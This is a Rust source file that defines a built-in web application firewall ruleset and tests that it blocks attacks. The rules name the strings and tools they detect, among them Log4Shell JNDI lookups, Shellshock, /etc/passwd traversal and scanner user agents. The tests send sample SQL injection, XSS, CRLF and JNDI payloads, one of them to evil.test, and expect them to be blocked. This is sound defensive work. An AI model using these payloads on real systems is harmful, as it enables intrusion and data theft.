//! Built-in zero-FP, high-throughput semantic WAF profiles compiled lazily on first use.

use std::sync::{Arc, OnceLock};

use zephrys::{HotReloadableWaf, Waf, WafBuilder};

/// Primary built-in profile ID for the production fast semantic WAF profile.
pub const BUILTIN_FAST_SEMANTIC_PROFILE_ID: &str = "zephrys-fast-semantic";

/// Alias accepted alongside [`BUILTIN_FAST_SEMANTIC_PROFILE_ID`].
pub const BUILTIN_FAST_SEMANTIC_ALIAS: &str = "builtin:fast-semantic";

/// Built-in high-signal, zero-CRS-overhead `SecLang` ruleset.
///
/// Key production defaults aligned with Cloudflare / AWS WAF managed baselines:
/// - Inbound-only (`SecResponseBodyAccess Off`, zero response buffering / Phase 4 stall).
/// - `64 KiB` request body inspection window with `ProcessPartial` (large uploads stream past).
/// - Zero `901` macro-state initialization overhead; pure `@detectSQLi`, `@detectXSS`, and
///   Dredge-fused multi-pattern LFI/RCE/Log4Shell/scanner/null-byte rules.
pub const FAST_SEMANTIC_RULESET: &str = r#"
SecRuleEngine On
SecRequestBodyAccess On
SecRequestBodyLimit 65536
SecRequestBodyInMemoryLimit 65536
SecRequestBodyLimitAction ProcessPartial
SecResponseBodyAccess Off
SecAuditEngine Off
SecArgumentsLimit 1000
SecPcreMatchLimit 100000
SecPcreMatchLimitRecursion 100000

# JSON / XML request body processor selection
SecRule REQUEST_HEADERS:Content-Type "@rx ^(?:application/(?:vnd\.api\+json|json|x-amz-json-1\.[01])|text/json)(?:\s*;.*)?$" \
    "id:100010,phase:1,pass,nolog,noauditlog,t:none,t:lowercase,ctl:requestBodyProcessor=JSON"
SecRule REQUEST_HEADERS:Content-Type "@rx ^(?:text/xml|application/(?:xml|soap\+xml|[^;]+\+xml))(?:\s*;.*)?$" \
    "id:100011,phase:1,pass,nolog,noauditlog,t:none,t:lowercase,ctl:requestBodyProcessor=XML"

# Phase 1: offensive scanner User-Agent signatures
SecRule REQUEST_HEADERS:User-Agent "@pm sqlmap nikto acunetix nuclei masscan zgrab dirbuster gobuster wpscan nessus openvas havij netsparker appscan burpsuite" \
    "id:100100,phase:1,deny,status:403,log,msg:'Offensive scanner detected',tag:'attack-scanner',severity:'CRITICAL'"

# Phase 1: null-byte / CRLF header splitting in request line & URI
SecRule REQUEST_URI_RAW "@rx (?i)(?:%00|\x00|%0d%0a|%0a%0d)" \
    "id:100101,phase:1,deny,status:403,log,msg:'Null byte or CRLF injection in URI',tag:'attack-protocol',severity:'CRITICAL'"

# Phase 1: Log4Shell / Shellshock / path traversal in raw URI & headers (excluding Cookie)
SecRule REQUEST_URI|REQUEST_HEADERS|!REQUEST_HEADERS:Cookie "@pm ${jndi: ${lower: ${upper: () { :; }; ../ ..\ ..%2f ..%5c %2e%2e%2f %2e%2e%5c /etc/passwd /etc/shadow /proc/self/" \
    "id:100102,phase:1,deny,status:403,log,t:none,t:urlDecodeUni,t:lowercase,msg:'High-confidence RCE or LFI payload in request headers/URI',tag:'attack-rce',severity:'CRITICAL'"

# Phase 1: SQLi / XSS in query string (fast libinjection gate)
SecRule ARGS_GET "@detectSQLi" \
    "id:100110,phase:1,deny,status:403,log,t:none,t:urlDecodeUni,msg:'SQL Injection detected in query',tag:'attack-sqli',severity:'CRITICAL'"
SecRule ARGS_GET "@detectXSS" \
    "id:100111,phase:1,deny,status:403,log,t:none,t:urlDecodeUni,msg:'XSS detected in query',tag:'attack-xss',severity:'CRITICAL'"

# Phase 2: semantic SQLi / XSS on POST/JSON/Cookie/XML arguments
SecRule ARGS_POST|REQUEST_COOKIES|XML:/* "@detectSQLi" \
    "id:100200,phase:2,deny,status:403,log,t:none,t:urlDecodeUni,msg:'SQL Injection detected in body/cookie',tag:'attack-sqli',severity:'CRITICAL'"
SecRule ARGS_POST|REQUEST_COOKIES|XML:/* "@detectXSS" \
    "id:100201,phase:2,deny,status:403,log,t:none,t:urlDecodeUni,msg:'XSS detected in body/cookie',tag:'attack-xss',severity:'CRITICAL'"

# Phase 2: high-confidence LFI / wrapper / RCE / deserialization signatures
SecRule ARGS|ARGS_NAMES|REQUEST_COOKIES "@pm ../ ..\ /etc/passwd /etc/shadow /proc/self/environ php://filter php://input expect:// data://text/html file:/// ${jndi: () { :; }; java.lang.runtime java.lang.processbuilder rO0ABQ" \
    "id:100210,phase:2,deny,status:403,log,t:none,t:urlDecodeUni,t:lowercase,msg:'High-confidence LFI/RCE/Java deserialization payload',tag:'attack-rce',severity:'CRITICAL'"
SecRule REQUEST_BODY "@pm ${jndi: () { :; }; java.lang.runtime java.lang.processbuilder rO0ABQ" \
    "id:100211,phase:2,deny,status:403,log,t:none,msg:'High-confidence RCE/deserialization payload in body',tag:'attack-rce',severity:'CRITICAL'"
SecRule ARGS|ARGS_NAMES "@rx (?i)(?:<\?(?:php|=)|\b(?:system|exec|passthru|shell_exec|popen|proc_open)\s*\(|;\s*(?:cat|id|whoami|uname|wget|curl)\b)" \
    "id:100212,phase:2,deny,status:403,log,t:none,t:urlDecodeUni,msg:'High-confidence command or PHP injection',tag:'attack-rce',severity:'CRITICAL'"
"#;

static FAST_SEMANTIC_WAF: OnceLock<Option<Arc<HotReloadableWaf>>> = OnceLock::new();

/// Returns `true` when `profile_id` refers to a built-in WAF profile.
#[must_use]
pub fn is_builtin_profile(profile_id: &str) -> bool {
    matches!(
        profile_id,
        BUILTIN_FAST_SEMANTIC_PROFILE_ID | BUILTIN_FAST_SEMANTIC_ALIAS
    )
}

/// Resolves a built-in [`HotReloadableWaf`] instance, compiling it lazily at most once.
#[must_use]
pub fn get_builtin_profile(profile_id: &str) -> Option<Arc<HotReloadableWaf>> {
    if !is_builtin_profile(profile_id) {
        return None;
    }
    FAST_SEMANTIC_WAF
        .get_or_init(|| {
            compile_fast_semantic()
                .ok()
                .map(|waf| Arc::new(HotReloadableWaf::new(waf)))
        })
        .clone()
}

fn compile_fast_semantic() -> Result<Waf, zephrys::CompileError> {
    let mut builder = WafBuilder::new();
    builder.add_directives_str(FAST_SEMANTIC_RULESET)?;
    builder.build()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::WafProfilePool;
    use crate::audit::noop_audit_sink;
    use crate::orchestrator::WafConnInfo;
    use http::{HeaderMap, HeaderValue, Method, Uri, Version};
    use nozdormu_proto::{SiteId, SiteWafBinding, WafMode, WafProfileId};

    fn eval_request(
        method: &Method,
        uri: &str,
        headers: &[(&str, &str)],
        body: Option<&[u8]>,
    ) -> Option<u16> {
        let pool = WafProfilePool::new();
        let binding = SiteWafBinding {
            profile_id: Some(WafProfileId::new(BUILTIN_FAST_SEMANTIC_PROFILE_ID)),
            mode: WafMode::On,
            disabled_rule_ids: Vec::new(),
            disabled_rule_ranges: Vec::new(),
            disabled_tags: Vec::new(),
        };
        let mut tx = pool
            .begin_transaction(&SiteId::new("test"), &binding, noop_audit_sink())
            .expect("built-in fast semantic profile must resolve");
        let conn = WafConnInfo {
            client_addr: "127.0.0.1:50000".parse().unwrap(),
            local_addr: "127.0.0.1:8080".parse().unwrap(),
        };
        let mut hmap = HeaderMap::new();
        for &(k, v) in headers {
            hmap.insert(
                http::header::HeaderName::from_bytes(k.as_bytes()).unwrap(),
                HeaderValue::from_str(v).unwrap(),
            );
        }
        let parsed_uri: Uri = uri.parse().unwrap();
        if let Some(intr) = tx.eval_phase1(conn, &parsed_uri, method, Version::HTTP_11, &hmap) {
            return Some(intr.status);
        }
        if let Some(b) = body {
            if let Some(intr) = tx.process_request_body_chunks(&[b]).unwrap() {
                return Some(intr.status);
            }
        } else if let Some(intr) = tx.process_request_body().unwrap() {
            return Some(intr.status);
        }
        None
    }

    #[test]
    fn fast_semantic_allows_benign_traffic() {
        // Benign GET with numeric IP Host
        assert_eq!(
            eval_request(
                &Method::GET,
                "/",
                &[("Host", "127.0.0.1:8080"), ("User-Agent", "curl/8.5")],
                None,
            ),
            None
        );
        // Benign JSON POST
        assert_eq!(
            eval_request(
                &Method::POST,
                "/api/v1/orders",
                &[
                    ("Host", "api.example.com"),
                    ("Content-Type", "application/json"),
                ],
                Some(br#"{"item":"book","qty":2}"#),
            ),
            None
        );
        // Benign 1 MiB form POST (`ProcessPartial` allows cleanly)
        let mut big = b"field=".to_vec();
        big.resize(1024 * 1024, b'a');
        assert_eq!(
            eval_request(
                &Method::POST,
                "/",
                &[
                    ("Host", "127.0.0.1:8080"),
                    ("Content-Type", "application/x-www-form-urlencoded"),
                ],
                Some(&big),
            ),
            None
        );
    }

    #[test]
    fn fast_semantic_blocks_attacks() {
        assert_eq!(
            eval_request(
                &Method::GET,
                "/?id=1%27%20or%201=1--",
                &[("Host", "example.com")],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/?q=%3Cscript%3Ealert(1)%3C/script%3E",
                &[("Host", "example.com")],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/download?file=../../etc/passwd",
                &[("Host", "example.com")],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/",
                &[
                    ("Host", "example.com"),
                    ("User-Agent", "${jndi:ldap://evil.test/a}"),
                ],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/",
                &[("Host", "example.com"), ("User-Agent", "sqlmap/1.8")],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::POST,
                "/login",
                &[
                    ("Host", "example.com"),
                    ("Content-Type", "application/x-www-form-urlencoded"),
                ],
                Some(b"user=admin%27%20OR%201%3D1--"),
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/test%00.php",
                &[("Host", "example.com")],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/redir?to=http://x%0D%0ASet-Cookie:a=1",
                &[("Host", "example.com")],
                None,
            ),
            Some(403)
        );
    }
}
